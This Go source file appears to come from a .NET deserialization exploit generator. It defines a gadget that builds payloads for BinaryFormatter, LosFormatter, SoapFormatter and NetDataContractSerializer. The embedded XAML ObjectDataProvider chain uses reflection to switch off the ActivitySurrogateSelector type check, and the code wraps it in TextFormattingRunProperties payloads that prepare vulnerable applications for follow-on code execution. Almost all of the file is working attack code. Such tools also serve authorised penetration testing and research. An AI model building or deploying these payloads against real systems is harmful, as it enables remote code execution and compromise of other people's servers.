package gadget

import (
	"fmt"

	"g0serial/internal/escape"
	"g0serial/internal/model"
	"g0serial/internal/spec"
)

func init() { Register(&ActivitySurrogateDisableTypeCheck{}) }

// xaml del flag
const disableTypeCheckXAML = `<ResourceDictionary
xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"
xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
xmlns:s="clr-namespace:System;assembly=mscorlib"
xmlns:c="clr-namespace:System.Configuration;assembly=System.Configuration"
xmlns:r="clr-namespace:System.Reflection;assembly=mscorlib">
    <ObjectDataProvider x:Key="type" ObjectType="{x:Type s:Type}" MethodName="GetType">
        <ObjectDataProvider.MethodParameters>
            <s:String>System.Workflow.ComponentModel.AppSettings, System.Workflow.ComponentModel, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35</s:String>
        </ObjectDataProvider.MethodParameters>
    </ObjectDataProvider>
    <ObjectDataProvider x:Key="field" ObjectInstance="{StaticResource type}" MethodName="GetField">
        <ObjectDataProvider.MethodParameters>
            <s:String>disableActivitySurrogateSelectorTypeCheck</s:String>
            <r:BindingFlags>40</r:BindingFlags>
        </ObjectDataProvider.MethodParameters>
    </ObjectDataProvider>
    <ObjectDataProvider x:Key="set" ObjectInstance="{StaticResource field}" MethodName="SetValue">
        <ObjectDataProvider.MethodParameters>
            <s:Object/>
            <s:Boolean>true</s:Boolean>
        </ObjectDataProvider.MethodParameters>
    </ObjectDataProvider>
    <ObjectDataProvider x:Key="setMethod" ObjectInstance="{x:Static c:ConfigurationManager.AppSettings}" MethodName ="Set">
        <ObjectDataProvider.MethodParameters>
            <s:String>microsoft:WorkflowComponentModel:DisableActivitySurrogateSelectorTypeCheck</s:String>
            <s:String>true</s:String>
        </ObjectDataProvider.MethodParameters>
    </ObjectDataProvider>
</ResourceDictionary>`

// companion
type ActivitySurrogateDisableTypeCheck struct{}

func (*ActivitySurrogateDisableTypeCheck) Name() string { return "ActivitySurrogateDisableTypeCheck" }

func (*ActivitySurrogateDisableTypeCheck) SupportedFormatters() []string {
	return []string{
		spec.FormatterBinaryFormatter,
		spec.FormatterLosFormatter,
		spec.FormatterSoapFormatter,
		spec.FormatterNetDataContractSerializer,
	}
}

func (g *ActivitySurrogateDisableTypeCheck) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	xaml := disableTypeCheckXAML

	switch formatter {
	case spec.FormatterBinaryFormatter, spec.FormatterLosFormatter:
		if opts.Variant == 2 {
			return BuildXAMLNode(xaml, formatter, opts)
		}
		return BuildXAMLStream(xaml), nil

	case spec.FormatterSoapFormatter, spec.FormatterNetDataContractSerializer:
		if opts.Variant != 2 {
			return nil, fmt.Errorf("variant 1 only supports BinaryFormatter and LosFormatter; use --variant 2 for XML formatters")
		}
		if opts.Minify {
			xaml = escape.MinifyXML(xaml)
		}
		escaped := escape.XMLText(xaml)
		if formatter == spec.FormatterSoapFormatter {
			body := fmt.Sprintf(`<a1:TextFormattingRunProperties id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/Microsoft.VisualStudio.Text.Formatting/Microsoft.PowerShell.Editor%%2C%%20Version%%3D3.0.0.0%%2C%%20Culture%%3Dneutral%%2C%%20PublicKeyToken%%3D31bf3856ad364e35">
<ForegroundBrush id="ref-3">%s</ForegroundBrush>
</a1:TextFormattingRunProperties>`, escaped)
			return model.Raw(fmt.Sprintf(soapEnvelope, body)), nil
		}
		t := `<root>
<a1:TextFormattingRunProperties z:Type="Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties" z:Assembly="Microsoft.PowerShell.Editor, Version=3.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/" xmlns="">
<ForegroundBrush>` + escaped + `</ForegroundBrush>
</a1:TextFormattingRunProperties>
</root>
`
		return model.Raw(t), nil

	default:
		return nil, fmt.Errorf("ActivitySurrogateDisableTypeCheck does not support formatter %q", formatter)
	}
}
